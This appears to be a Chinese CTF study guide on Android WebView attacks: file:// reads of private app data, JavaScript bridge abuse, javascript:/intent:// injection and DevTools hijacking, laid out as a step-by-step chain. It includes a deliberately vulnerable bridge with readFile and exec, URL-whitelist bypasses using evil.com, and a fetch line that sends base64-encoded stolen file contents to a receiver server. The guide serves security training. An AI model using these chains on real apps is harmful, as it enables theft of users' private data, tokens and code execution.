---
title: "CTF Mobile - Android WebView 本地文件与桥接攻击"
categories: ["mobile"]
topics:
  - "setAllowFileAccess 系列默认值变化"
  - "file:// 读取应用私有目录"
  - "addJavascriptInterface 注解与反射边界"
  - "loadUrl 的 javascript:/data:/intent: 伪协议"
  - "WebViewClient 校验缺失与 Universal XSS"
  - "WebView 远程调试与内存取证"
signals:
  - "smali 中出现 Landroid/webkit/WebView;->loadUrl 且参数来自 Intent extra 或 deeplink"
  - "反编译代码含 addJavascriptInterface 与 @JavascriptInterface 注解方法"
  - "manifest 中 Activity 声明 android:exported=\"true\" 且带 BROWSABLE intent-filter"
  - "存在 res/xml/network_security_config.xml 且 cleartextTrafficPermitted=\"true\""
  - "dumpsys webviewupdate 显示 WebView 版本与 provider 包名"
  - "APK 中存在 assets/ 下 HTML/JS 且引用了 window.android 或 window.app 对象"
  - "应用启动后 chrome://inspect 能看到 webview_devtools_remote_<pid> 套接字"
load_when: "目标应用使用 WebView 承载网页或混合开发、存在可被外部拉起的 Activity、或需要判断 file:// 与 JS 桥接可利用性时加载本文"
---

# CTF Mobile - Android WebView 本地文件与桥接攻击

> **适用版本**：Android 4.4–16（WebView 基于 Chromium 起于 4.4/API 19）；重点覆盖 API 16 的同源默认值、API 17 的注解限制、API 30 的 `setAllowFileAccess` 默认翻转、API 33 的 `addWebMessageListener` 行为；androidx.webkit 1.4–1.13
> **最后更新**：2026-12-13
> **覆盖**：WebSettings 默认值矩阵、file:// 与 android_asset 的可读边界、JS 桥接的注解与反射限制、伪协议与重定向链、DevTools 远程调试取证明
> **参考**：Android WebSettings/WebView/JavascriptInterface 参考文档、androidx WebViewAssetLoader、Chrome Remote Debugging、OWASP MASTG

**目录**

- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

## 识别与 Triage

- 看到 `WebView.loadUrl(...)` 的实参来自 `getIntent().getStringExtra("url")` 或 deeplink 的 query → 判定存在外部可控加载点，是本地文件读取与 Universal XSS 的前置条件。
- 看到 `addJavascriptInterface(obj, "android")` 且桥接对象的方法带 `@JavascriptInterface` → 判定存在 JS 到 Java 的调用面，下一步枚举这些方法能做什么。
- 看到 `setAllowFileAccess(true)` 显式调用 → 判定可以 `file://` 读应用私有目录，配合任意 URL 加载即构成任意文件读取。
- 看到 `setAllowFileAccessFromFileURLs(true)` 或 `setAllowUniversalAccessFromFileURLs(true)` → 判定 `file://` 页面可发起 XHR，能把文件内容外带。
- 看到 `shouldOverrideUrlLoading` 未重写或直接 `return false` → 判定外部 scheme 会被系统处理，可构造 `intent://` 跳出 WebView 打开任意导出组件。
- 看到 `onReceivedSslError` 中调用 `handler.proceed()` → 判定 TLS 错误被无条件忽略，抓包与中间人成本归零。
- 看到 manifest 中的 Activity 为 `exported="true"` 且含 `scheme="http|https"` 的 BROWSABLE filter → 判定可被任意网页/应用拉起并注入 URL。
- 看到 `assets/` 下有 `index.html` 引用 `window.Android` 之类对象 → 判定为混合开发，重点转向桥接方法而非文件读取。
- 看到 `WebSettings.setJavaScriptEnabled(true)` 且加载 `http://` 明文源 → 判定 JS 可执行且可被中间人篡改，攻击面从本地扩到网络。
- 看到 `setWebContentsDebuggingEnabled(true)` 或 `BuildConfig.DEBUG` 分支开启它 → 判定可直接用 `chrome://inspect` 接管页面，无需逆向桥接协议。
- 看到 `usesCleartextTraffic="true"` + WebView 加载 `http://` → 判定可做 DNS/HTTP 劫持注入 JS，绕过前端校验。
- 看到 `WebViewClient.shouldInterceptRequest` 仅按 URL 前缀白名单 → 判定可用 `../`、`%2e%2e`、大小写绕过读取非预期路径。
- 看到 `WebChromeClient.onJsPrompt/onConsoleMessage` 被重写并回传数据 → 判定存在 JS→Java 的旁路通道，可用于在无桥接时外带数据。

决策分支（每条对应一个可执行动作）：

- URL 可控且 `allowFileAccess=true` → 直接 `file:///data/data/<pkg>/shared_prefs/<name>.xml` 读取，或用 `file:///proc/self/maps` 探测。
- URL 可控但 `allowFileAccess=false` → 转 `file:///android_asset/`（该路径不受 allowFileAccess 限制）与 `file:///android_res/`。
- 桥接对象存在 → 用 DevTools `Runtime.evaluate` 逐个枚举 `Object.getOwnPropertyNames(window.android)`。
- 桥接不存在但 JS 可执行 → 用 `javascript:` 伪协议或 `data:text/html` 直接注入，前提是能控制 `loadUrl` 参数。
- 只有 deeplink 可控 → 先确认 deeplink 是否直接进入 `loadUrl`，是则拼接 `javascript:` 前缀。
- 应用开了远程调试 → `adb forward` + DevTools Console 直接执行 JS，省去构造 deeplink。
- 明文 HTTP 可劫持 → 在响应里注入 `<script>` 调用桥接方法，绕过一切本地校验。
- 全部被封 → 走静态分析确认 `WebViewAssetLoader` 的域名常量，再尝试路径穿越到 `assets` 之外。

按序补测清单（命中即止）：

1. `apkanalyzer manifest print app.apk | grep -A5 "android:name=\"android.webkit.WebView\""` 看是否有全局配置。
2. `grep -rn "loadUrl\|loadDataWithBaseURL\|evaluateJavascript" smali*/ | head` 定位所有加载点。
3. 对每个加载点回溯实参来源：Intent extra、deeplink、SharedPreferences、服务端下发。
4. `grep -rn "addJavascriptInterface\|@JavascriptInterface" smali*/` 列出桥接类与方法签名。
5. 运行应用后 `adb shell cat /proc/net/unix | grep webview_devtools` 判断调试端口是否存在。
6. `adb shell run-as <pkg> ls -l /data/data/<pkg>/shared_prefs/` 确认可读目标文件清单。
7. 构造最小 PoC URL 用 `adb shell am start -a android.intent.action.VIEW -d "<url>"` 验证是否真的进入 WebView。

## 核心知识点

### WebSettings 默认值矩阵与版本差异

- `setJavaScriptEnabled` 默认 `false`，必须显式开启；`javascript:` 伪协议与 `evaluateJavascript` 都受此开关约束。
- `setAllowFileAccess`：API 30（Android 11）以下默认 `true`，targetSdk 30 起默认 `false`；关闭后 `file:///android_asset/` 与 `file:///android_res/` 仍可访问。
- `setAllowFileAccessFromFileURLs` 自 API 16（JELLY_BEAN）起默认 `false`，控制 `file://` 页面能否用 XHR/`<iframe>` 读别的 `file://`。
- `setAllowUniversalAccessFromFileURLs` 自 API 16 起默认 `false`，打开后 `file://` 页面可访问任意来源，是最危险的开关。
- `setAllowContentAccess` 默认 `true`，允许 `content://` 加载，配合 `FileProvider` 可读共享目录。
- `setDomStorageEnabled` 默认 `false`，`localStorage`/`sessionStorage` 在未开启时静默失败，常被误判为 JS 未执行。
- `setMixedContentMode` 默认 `MIXED_CONTENT_NEVER_ALLOW`（API 21+），HTTPS 页面内嵌 HTTP 资源会被阻断。
- `setDatabaseEnabled`、`setGeolocationEnabled` 等老开关在 API 30+ 已被移除或无效，写利用脚本时不要依赖。
- `setWebContentsDebuggingEnabled(true)` 是静态方法，对所有 WebView 实例生效，`BuildConfig.DEBUG` 分支里常被误留到 release。

| 开关 | API ≤ 29 默认 | API 30+ 默认 | 打开后的直接后果 |
| --- | --- | --- | --- |
| setAllowFileAccess | true | false | `file://` 可读应用私有目录 |
| setAllowFileAccessFromFileURLs | false | false | `file://` 页面可 XHR 其它 file |
| setAllowUniversalAccessFromFileURLs | false | false | file 页面可访问任意源，等同沙箱失效 |
| setAllowContentAccess | true | true | 可加载 `content://`，配合 Provider 越权 |
| setJavaScriptEnabled | false | false | JS 执行，伪协议与桥接才可用 |

### file:// 的三种可读边界

- `file:///android_asset/` 与 `file:///android_res/` 是虚拟根，即使 `setAllowFileAccess(false)` 也仍可加载，常被当作「只读资产」忽略。
- `file:///data/data/<pkg>/` 的读取权限取决于 WebView 渲染进程的 UID：单进程模型下就是应用自身 UID，能读私有目录。
- `file:///sdcard/` 需要 `READ_EXTERNAL_STORAGE`（API 33 起为 `READ_MEDIA_*`），且受 Scoped Storage 限制。
- WebView 的 `file://` 同源策略把每个文件视为独立 opaque origin，因此跨文件读取必须开 `allowFileAccessFromFileURLs`。
- `loadDataWithBaseURL("file:///android_asset/", html, ...)` 会把相对路径解析到 asset 根，是常见的本地页面加载写法。
- `file://` 读取的典型目标：`shared_prefs/*.xml`、`databases/*.db`、`files/token`、`cache/`、`/proc/self/maps`。
- 读取二进制文件（db、so）时页面无法直接渲染，需要用 XHR + `arraybuffer` + base64 外带，依赖 `allowFileAccessFromFileURLs`。

### addJavascriptInterface 的注解与反射边界

- API 17（Jelly Bean MR1）起，只有标注 `@JavascriptInterface` 的 public 方法才会暴露给 JS，未标注的一律不可见。
- API 17 之前无此限制，`obj.getClass().forName("java.lang.Runtime")` 可直接拿到 `Runtime` 并执行命令，是早期 WebView RCE 的主因。
- 桥接方法返回的 Java 对象，其上的 `@JavascriptInterface` 方法同样会被暴露，形成链式调用面。
- 桥接对象名会挂到 `window` 上，JS 侧通过 `window.<name>.<method>()` 调用，返回值会被转换为 JS 基本类型或包装对象。
- `@JavascriptInterface` 方法运行在 WebView 的 JavaBridge 线程，不在 UI 线程，直接操作 View 会抛 `CalledFromWrongThreadException`。
- 常见危险方法形态：`String readFile(String path)`、`void exec(String cmd)`、`String getToken()`、`void openUrl(String url)`。
- 桥接方法里若直接拼接 SQL、文件路径或 `Runtime.exec`，即从「信息泄露」升级为「任意文件读写/命令执行」。
- `addJavascriptInterface` 的第二个参数若与页面已有变量同名，会覆盖页面逻辑，可用于劫持前端加密函数。

```java
// 反编译中高频出现的危险桥接形态
public class JsBridge {
    @JavascriptInterface
    public String readFile(String path) throws IOException {
        return new String(Files.readAllBytes(Paths.get(path))); // 任意路径读取
    }
    @JavascriptInterface
    public void exec(String cmd) throws IOException {
        Runtime.getRuntime().exec(cmd); // 任意命令执行
    }
}
```

### 伪协议与 URL 分发链

- `loadUrl("javascript:alert(1)")` 在 `setJavaScriptEnabled(true)` 时执行于当前页面上下文，不需要用户交互。
- `loadUrl("data:text/html,<script>...</script>")` 会创建新的 opaque origin 页面，无法直接读宿主页面 DOM，但可访问已注入的桥接对象。
- `intent://<host>/<path>#Intent;scheme=xxx;package=yyy;end` 在 `shouldOverrideUrlLoading` 返回 false 时由系统解析，可拉起任意导出组件。
- `Intent.parseUri(uri, Intent.URI_INTENT_SCHEME)` 若不校验 `getPackage()` 与 `getComponent()`，攻击者可指定任意目标组件并携带 extra。
- `shouldOverrideUrlLoading` 返回 `true` 表示应用自行处理（通常丢弃），返回 `false` 则交给 WebView 默认逻辑，后者才是漏洞温床。
- `WebViewClient` 缺失时，所有 scheme 都会走默认处理，`tel:`、`sms:`、`market:`、`intent:` 全部可被触发。
- 重定向链（短链 302 → `intent://`）可绕过仅在首次加载时做的域名白名单校验。
- `WebViewClient.shouldInterceptRequest` 只影响资源加载，不影响顶层导航，不能当作 URL 白名单使用。

### Universal XSS 与远程调试

- Universal XSS 的成因是「攻击者可控内容」与「高权限桥接/本地文件访问」处于同一 WebView 实例，任一环单独存在都不够。
- 触发链：外部 deeplink → `loadUrl(attacker_url)` → 页面内 `window.bridge.readFile('/data/data/...')` → 回传。
- `setWebContentsDebuggingEnabled(true)` 开启后，每个 WebView 进程暴露抽象 Unix socket `webview_devtools_remote_<pid>`。
- 连接方式：`adb forward tcp:9222 localabstract:webview_devtools_remote_<pid>`，浏览器打开 `chrome://inspect` 即可看到页面。
- DevTools 的 Console 等价于页面内任意 JS 执行，可直接调用桥接方法、读 `localStorage`、导出 DOM。
- DevTools 的 `Network` 面板能看到 `file://` 请求的响应体，是读私有文件最省事的手段。
- 远程调试在 release 包里也可能被 `BuildConfig.DEBUG` 误开，CTF 里优先检查 `dumpsys webviewupdate` 与 socket 列表。
- `WebViewAssetLoader` 把本地资产映射到 `https://appassets.androidplatform.net/`，能消除 `file://` 读取面，但映射目录之外的路径仍可能被穿越。

### 时效性：当前版本窗口与失效分层

- **分层口径**：L1 规范/算法层（file scheme 的同源模型、URL scheme 分发与 intent 解析语义）｜L2 实现/库层（WebSettings 各开关默认值、androidx.webkit、WebViewAssetLoader）｜L3 工具/环境层（targetSdk 行为、WebView provider 版本、调试 socket、分区存储）｜L4 题型/出题层（file 直读、JS 桥接、deeplink 注入、Universal XSS）；同一个 PoC 在 targetSdk 29 与 35 的包上结论可能相反，先判 SDK 再判开关。
- **L1｜`file://` 的 opaque origin**：仍然成立。每个 file 被视为独立不透明源，跨文件读取必须开 `setAllowFileAccessFromFileURLs`，`data:` 页面同样是新源、拿不到宿主 DOM 但能调已注入的桥接对象；这套语义从 API 16（2012）延续到 Android 16 的 WebView，不随开关默认值变化。
- **L2｜`setAllowFileAccess` 默认值翻转**：窗口收窄。API 29 及以下默认 `true`，targetSdk 30（Android 11，2020）起默认 `false`，2023 年后的题必须显式找到 `setAllowFileAccess(true)` 才能读 `/data/data`；而 `file:///android_asset/` 与 `file:///android_res/` 不受该开关约束，仍是稳定的绕过面。
- **L2｜`addJavascriptInterface` 的注解限制**：仍然成立。API 17（2013）起只有标了 `@JavascriptInterface` 的 public 方法才暴露，`getClass().forName("java.lang.Runtime")` 那条老链早已失效；现在得分点变成「桥接方法本身能不能读文件、发请求、执行命令」，静态搜注解方法名比找反射链高效。
- **L2｜`setAllowUniversalAccessFromFileURLs` 默认 false**：仍然成立。API 16 起默认关闭，一旦显式打开等于渲染进程沙箱失效，是正文决策分支里优先级最高的一条；题目若调了它，直接用 XHR 以 arraybuffer 读二进制再 base64 外带，可绕开页面渲染限制。
- **L2｜WebViewAssetLoader 与 WebMessageListener**：窗口收窄。androidx.webkit 1.4（2021）引入带 allowed origin 白名单的 `WebMessageListener`，1.13 仍在维护（以发布说明为准），新工程迁移后 `file://` 读取面基本消失；可打的点变成映射目录之外的路径穿越与未规范化的 `PathHandler`，判据从「file 能不能读」改为「appassets 域名下能不能穿越」。
- **L3｜调试开关与 devtools socket**：仍然成立。`setWebContentsDebuggingEnabled` 是静态方法、对全部实例生效，打开后每个渲染进程暴露 `webview_devtools_remote_<pid>` 抽象 socket，`adb forward` 之后 Chrome 的 Inspect 页面即可执行任意 JS；Android 14/15 上 WebView 与 Chrome 共用 Trichrome，版本随 Chrome 走，`dumpsys webviewupdate` 仍是确认 provider 的第一步。
- **L3｜分区存储对 `file:///sdcard/` 的影响**：窗口收窄。Android 10（API 29）引入、Android 11 强制的分区存储让共享目录读取要 `READ_EXTERNAL_STORAGE`（API 33 起拆成 `READ_MEDIA_*`）且受媒体类型限制；题里若目标放在共享目录，优先改读应用私有目录或走 `content://`，别在权限上耗时间。
- **L3｜`android:exported` 与 deeplink 入口**：仍然成立。Android 12（API 31）起带 filter 的 Activity 必须显式声明 exported，隐式导出入口消失，但「显式导出 + BROWSABLE filter」仍是主流注入点；`intent://` 能否跳出取决于 `shouldOverrideUrlLoading` 的返回值，静态看有没有重写这个方法最快。
- **L3｜明文 HTTP 与 `usesCleartextTraffic`**：条件可用。targetSdk 28（Android 9）起默认禁止明文，要显式打开或由 network security config 放行；老 writeup 里「中间人替换响应注入 script」的路径在新包上常因这个默认值走不通，先 `apkanalyzer manifest print` 确认再设计载荷。
- **L4｜题型重心转移**：条件可用。2016–2019 的题以 `file://` 直读私有目录为主，targetSdk 30+ 之后重心转到 JS 桥接与 `WebMessageListener` 的 origin 校验，纯 `javascript:` 伪协议题变少但没消失；做题顺序建议先判 targetSdk，再判开关，最后才谈桥接。
- **验证**：`apkanalyzer manifest print app.apk | grep -iE "targetSdk|exported|usesCleartextTraffic"` 定基线，`grep -rn "setAllowFileAccess\|addJavascriptInterface\|setWebContentsDebuggingEnabled"` 找显式调用，再 `adb shell am start -n pkg/.WebActivity -d "file:///data/data/<pkg>/shared_prefs/x.xml"` 并 `adb shell cat /proc/net/unix | grep webview_devtools`，页面渲染出 XML 内容或 Console 能执行脚本才算链路成立。

## 攻击链与解题流程

### Step 1 枚举所有 WebView 实例与加载点

**目的**：确定「谁能加载谁」，把可控输入（Intent、deeplink、服务端下发）与 WebView 加载动作连起来。

**命令**：

```bash
apktool d -f app.apk -o src
grep -rn "Landroid/webkit/WebView;" src/smali*/ | head -20
grep -rn "loadUrl\|loadDataWithBaseURL\|evaluateJavascript" src/smali*/ | head -40
grep -rn "addJavascriptInterface\|setAllowFileAccess\|setJavaScriptEnabled" src/smali*/
```

**失败分支**：`smali` 为空说明加固，改用 `frida-dexdump` 内存 dump；代码在 `classes.dex` 之外（动态加载）则 hook `DexClassLoader`；只有 so 层使用 WebView 时改用 `jadx` 的 cross-reference 定位。

### Step 2 回溯 URL 参数来源与校验

**目的**：判断 URL 是否真能被外部控制，以及存在哪些白名单/协议校验可以绕过。

**命令**：

```bash
jadx -d out app.apk
grep -rn "getStringExtra\|getQueryParameter\|Uri.parse" out/sources/ | grep -i "url\|link\|redirect"
grep -rn "startsWith(\"http\|matches(\|Pattern.compile" out/sources/ | head -20
```

**失败分支**：参数经加密/签名校验时，hook 对应解密函数（`frida -U -f <pkg> -l hook.js`）直接拿明文；白名单用 `startsWith` 时尝试 `http://evil.com?x=http://trusted` 或 `http://trusted.evil.com`；校验发生在 native 则改用 `Frida Interceptor` 打 `JNI` 层。

### Step 3 构造最小 PoC 并确认进入 WebView

**目的**：先用无害 payload（如 `alert` 或加载自有页面）证明链路成立，再上读取/执行载荷。

**命令**：

```bash
adb shell am start -n com.target/.WebActivity -d "http://10.0.2.2:8000/poc.html"
adb shell am start -a android.intent.action.VIEW -d "myscheme://open?url=http://10.0.2.2:8000/poc.html"
adb logcat -s chromium:V WebViewFactory:V
```

**失败分支**：Activity 未导出则改用同应用内的 deeplink 路由；被 `isValidUrl` 拦截则用 `http://trusted.com@10.0.2.2/` 之类 userinfo 混淆；`am start` 无反应时确认包名与 Activity 全名，用 `dumpsys package | grep -A3 "android.intent.action.VIEW"` 反查实际入口。

### Step 4 落地读取或桥接调用

**目的**：把「页面可控」转化为「文件内容可控」或「Java 方法可调」，这是本题的得分点。

**命令**：

```bash
# 页面内执行（DevTools Console 或注入脚本）
# window.bridge.readFile('/data/data/com.target/shared_prefs/config.xml')
adb forward tcp:9222 localabstract:webview_devtools_remote_$(adb shell pidof com.target)
curl -s http://127.0.0.1:9222/json | jq -r '.[0].webSocketDebuggerUrl'
```

**失败分支**：`allowFileAccess=false` 时改读 `file:///android_asset/` 与 `file:///android_res/raw/`；桥接不存在则用 `javascript:` 伪协议在页面上下文执行；DevTools 未开则退回 deeplink 注入 `<img src=x onerror=...>` 的存储型 XSS 路径。

### Step 5 外带数据并横向

**目的**：把读到的内容送出设备或转化为进一步权限，形成完整利用链。

**命令**：

```bash
# 起一个接收端
python3 -m http.server 8000
# 页面内：fetch('http://10.0.2.2:8000/?d=' + btoa(data))
adb shell "run-as com.target cat /data/data/com.target/shared_prefs/config.xml"
```

**失败分支**：CSP 阻止外连则改用 `img`/`link` 预加载或 DNS 外带；无网络权限则在页面内把数据写入 `localStorage` 后用 DevTools 取；需要提权时把读到的 token 用于导出组件调用，形成「WebView 读文件 → token → 内部 API」链。

## 常见变体与绕过

- **file:// 直读私有目录**：`loadUrl` 参数可控且 `allowFileAccess=true`；判据是页面直接渲染出 XML 文本，或 `file:///data/data/<pkg>/shared_prefs/x.xml` 返回 200 而非 `ERR_ACCESS_DENIED`。
- **file 同源 XHR 外带**：开了 `allowFileAccessFromFileURLs`；判据是页面内 `fetch('file:///...')` 不抛 `Cross origin requests are only supported for protocol schemes`。
- **android_asset 绕过**：`allowFileAccess=false` 仍可读资产；判据是 `file:///android_asset/` 加载成功而 `file:///data/` 失败。
- **javascript: 伪协议注入**：`loadUrl` 直接拼接用户输入；判据是把 URL 换成 `javascript:document.title=1` 后标题变化。
- **data: URI 注入**：`loadUrl("data:text/html," + input)`；判据是输入 `"><script>` 后脚本执行，且新页面无宿主 DOM。
- **intent: scheme 跳出**：`shouldOverrideUrlLoading` 缺失；判据是点击链接后系统弹出「打开方式」或直接跳到另一个 Activity。
- **桥接方法反射链**：注解方法返回任意对象；判据是 `Object.getOwnPropertyNames(window.bridge)` 出现预期外的方法名。
- **SSL 错误忽略**：`onReceivedSslError` 调用 `proceed()`；判据是自签证书站点可正常加载。
- **明文 HTTP 注入**：`usesCleartextTraffic=true` 且页面走 HTTP；判据是中间人替换响应后页面行为改变。
- **远程调试残留**：`setWebContentsDebuggingEnabled(true)`；判据是 `chrome://inspect` 列出目标页面且 Console 可执行。
- **WebViewAssetLoader 路径穿越**：自定义 `PathHandler` 未规范化；判据是 `https://appassets.androidplatform.net/assets/../../` 返回非预期文件。
- **content:// 越权**：`setAllowContentAccess` 默认 true 且存在导出 Provider；判据是 `content://<authority>/<path>` 在页面内可读。

## 工具与脚本模板

- `apktool d -f app.apk -o src`：解包取 smali 与资源，定位 WebView 调用点。
- `jadx -d out app.apk`：反编译为 Java，便于追踪参数来源与校验逻辑。
- `apkanalyzer manifest print app.apk`：快速看 `exported`、intent-filter、`usesCleartextTraffic`。
- `aapt2 dump xmltree app.apk --file AndroidManifest.xml`：无 apktool 时的 manifest 兜底查看。
- `adb shell am start -n <pkg>/<activity> -d "<url>"`：显式拉起指定 Activity 并注入 URL。
- `adb shell am start -a android.intent.action.VIEW -d "<scheme>://..."`：走隐式 intent 触发 deeplink。
- `adb forward tcp:9222 localabstract:webview_devtools_remote_<pid>`：把 WebView 调试 socket 映射到本机。
- `chrome://inspect`（浏览器）：连接后可用 Console/Network 直接读页面与文件响应。
- `frida -U -f <pkg> -l hook_webview.js`：hook `loadUrl`、`addJavascriptInterface` 打印实参。
- `objection -g <pkg> explore` 后 `android webview` 子命令：列出 WebView 状态与调试开关。
- `dumpsys webviewupdate`：确认 WebView 实现包与版本，判断 Chromium 行为差异。
- `adb shell cat /proc/net/unix | grep webview_devtools`：不用 forward 也能确认调试 socket 是否存在。
- `tcpdump -i any -s0 -w cap.pcap port 80`：抓明文 HTTP，用于中间人注入验证。
- `python3 -m http.server 8000`：起 PoC 托管与数据接收端，最省事的外带通道。

最小可用脚本：从 APK 中批量抽出 WebView 危险调用点并标注上下文。

```python
# 依赖: pip install androguard
from androguard.misc import AnalyzeAPK

apk_path = "app.apk"
_, dexes, dx = AnalyzeAPK(apk_path)
TARGETS = ("loadUrl", "addJavascriptInterface", "setAllowFileAccess",
           "setAllowFileAccessFromFileURLs", "setJavaScriptEnabled",
           "setWebContentsDebuggingEnabled")

for dex in dexes:
    for method in dex.get_methods():
        insns = list(method.get_instructions())
        for idx, ins in enumerate(insns):
            if ins.get_name() not in TARGETS:
                continue
            print(f"{method.class_name} {method.name} -> {ins.get_name()}")
            # 打印该指令前 5 条内的字符串常量，定位实参来源
            for near in insns[max(0, idx - 5): idx]:
                if near.get_name() == "const-string":
                    print("   arg:", near.get_output())
```

## 易错点与验证

| 现象 | 原因 | 对策 |
| --- | --- | --- |
| `file:///data/data/...` 返回 ERR_ACCESS_DENIED | targetSdk 30+ 默认 `allowFileAccess=false` | 找显式 `setAllowFileAccess(true)` 的路径，或改读 android_asset |
| 桥接方法在 JS 里 undefined | 方法未加 `@JavascriptInterface`，或不是 public | 逐个核对注解与方法可见性，注意重载方法 |
| `javascript:` 无反应 | `setJavaScriptEnabled(false)` 或页面已跳转 | 先确认 JS 开关，再确认当前页面仍在原 URL |
| 页面加载了但读不到文件 | 缺少 `READ_EXTERNAL_STORAGE`，或文件在别的 UID 下 | 换应用私有目录，或用 Provider 授权 |
| `chrome://inspect` 看不到页面 | 调试开关关闭，或 WebView 在子进程 | 检查 `webview_devtools_remote_<pid>` socket 与多进程配置 |
| `intent://` 无反应 | `shouldOverrideUrlLoading` 返回 true 并丢弃 | 改用 deeplink 直接进入导出 Activity |
| 注入的 `<script>` 不执行 | CSP `script-src 'self'` 或 mixed content 被拦 | 找 CSP 未覆盖的内联事件或改走 `data:` 页面 |
| XHR 读 file 报跨域 | 未开 `allowFileAccessFromFileURLs` | 改用页面内 `<iframe>` + `file://` 或直接让原生读 |

验证清单（每条都可证伪）：

- 验证：`adb shell am start` 拉起后 `logcat` 出现 `chromium` 的页面导航日志，且 URL 与传入一致，才算可控加载成立。
- 验证：DevTools Console 里 `window.<bridge>` 不为 undefined 且能列出方法名，才算桥接真实存在。
- 验证：读取的目标文件内容包含可识别的唯一字符串（如 token 前缀），才算文件读取成功而非渲染了错误页。
- 验证：把 `allowFileAccess` 相关调用 patch 掉后同一 PoC 失效，才算确认因果链。
- 验证：外带端 `http.server` 访问日志出现带数据的 GET，且解码后与文件内容一致，才算数据闭环。
- 验证：`dumpsys package` 中目标 Activity 的 `exported=true` 与实际 `am start` 成功一致，才算入口判定无误。

## 进阶方向

- 在同一 APK 上对比 `WebViewAssetLoader` 与 `file://` 两种加载方式的实际可读路径集合，量化「迁移到 https://appassets 是否真的消除了任意读」。
- 研究 Android 8+ 多进程 WebView 的沙箱边界，验证渲染进程 UID 与 `file://` 可读私有目录之间的关系。
- 构造 `intent://` 到导出组件的自动链，实验 `Intent.parseUri` 在不同 API 级别对 `component`、`package`、`selector` 字段的解析差异。
- 分析 `@JavascriptInterface` 方法返回对象时的反射暴露深度，验证能否从返回值一路调到 `ClassLoader`。
- 研究 CSP 与 `data:` 页面组合下的绕过面，测试 `script-src` 缺省时内联事件与 `import()` 的可行性。
- 对比 `WebMessageListener`（androidx.webkit）与传统桥接的鉴权差异，寻找 allowed origin 列表被绕过的条件。
- 实验 DevTools 协议（CDP）在移动端的完整能力面，评估 `Page.navigate`、`Runtime.evaluate`、`Network.getResponseBody` 对 `file://` 的覆盖。

## 参考来源

- Android Developers, WebSettings: https://developer.android.com/reference/android/webkit/WebSettings （访问于 2026-12-13）
- Android Developers, WebView: https://developer.android.com/reference/android/webkit/WebView （访问于 2026-12-13）
- Android Developers, JavascriptInterface: https://developer.android.com/reference/android/webkit/JavascriptInterface （访问于 2026-12-13）
- Android Developers, WebViewClient: https://developer.android.com/reference/android/webkit/WebViewClient （访问于 2026-12-13）
- Android Developers, WebViewAssetLoader: https://developer.android.com/reference/androidx/webkit/WebViewAssetLoader （访问于 2026-12-13）
- Chrome Developers, Remote debug Android devices: https://developer.chrome.com/docs/devtools/remote-debugging/ （访问于 2026-12-13）
- OWASP MASTG: https://mas.owasp.org/MASTG/ （访问于 2026-12-13）
- Android Developers, Android 11 behavior changes: https://developer.android.com/about/versions/11/behavior-changes-11 （访问于 2026-12-13）
- Apktool: https://github.com/iBotPeaches/Apktool （访问于 2026-12-13）
